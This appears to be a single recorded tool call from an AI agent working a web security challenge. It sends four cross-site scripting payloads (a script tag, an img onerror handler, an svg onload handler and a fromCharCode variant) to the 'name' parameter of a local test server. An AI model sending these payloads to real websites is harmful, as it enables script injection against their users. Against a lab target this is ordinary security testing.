# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["\u003cscript\u003ealert`XSS`\u003c/script\u003e","\u003cimg src=x onerror=alert`XSS`\u003e","\u003csvg onload=alert`XSS`\u003e","\u003cscript\u003ealert(String.fromCharCode(88,83,83))\u003c/script\u003e"]}},"identifier":"xss_quoteless_batch"}
```

